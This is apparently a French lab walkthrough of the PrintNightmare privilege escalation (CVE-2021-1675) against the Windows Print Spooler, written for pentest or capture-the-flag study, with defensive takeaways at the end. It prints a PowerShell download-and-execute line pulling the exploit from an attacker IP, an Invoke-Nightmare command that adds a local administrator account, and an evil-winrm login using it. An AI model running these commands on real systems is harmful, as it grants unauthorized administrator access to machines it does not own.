---
description: Exploitation du service Spooler Windows via PrintNightmare dans un lab.
icon: print
---

# Spooler d'impression - PrintNightmare

{% hint style="info" %}
`spoolsv.exe` correspond au service Spooler Windows. Lorsqu'il est vulnérable, une exploitation de type PrintNightmare peut permettre une élévation de privilèges locale ou distante selon le contexte.
{% endhint %}

## Repérage

Un service Spooler exposé ou actif doit être corrélé avec la version Windows et les correctifs installés.

<figure><img src="../../.gitbook/assets/image (1182).png" alt=""><figcaption></figcaption></figure>

## Exploit de lab

{% embed url="https://github.com/calebstewart/CVE-2021-1675" %}

<figure><img src="../../.gitbook/assets/image (1184).png" alt=""><figcaption></figcaption></figure>

Charger le script:

```powershell
IEX(New-Object Net.WebClient).downloadString('http://10.10.14.7/CVE-2021-1675.ps1')
```

Créer un utilisateur administrateur dans le lab:

```powershell
Invoke-Nightmare -DriverName "Xerox" -NewUser "jordan" -NewPassword "jordan1234!$"
```

<figure><img src="../../.gitbook/assets/image (1185).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (1187).png" alt=""><figcaption></figcaption></figure>

## Connexion

```powershell
evil-winrm -i 10.10.11.106 -u 'jordan' -p 'jordan1234!$'
```

<figure><img src="../../.gitbook/assets/image (1186).png" alt=""><figcaption></figcaption></figure>

## À retenir

* Confirmer la vulnérabilité avec la version et les patchs.
* Désactiver le Spooler lorsqu'il n'est pas nécessaire, surtout sur serveurs sensibles.
* Surveiller la création soudaine de comptes administrateurs locaux.
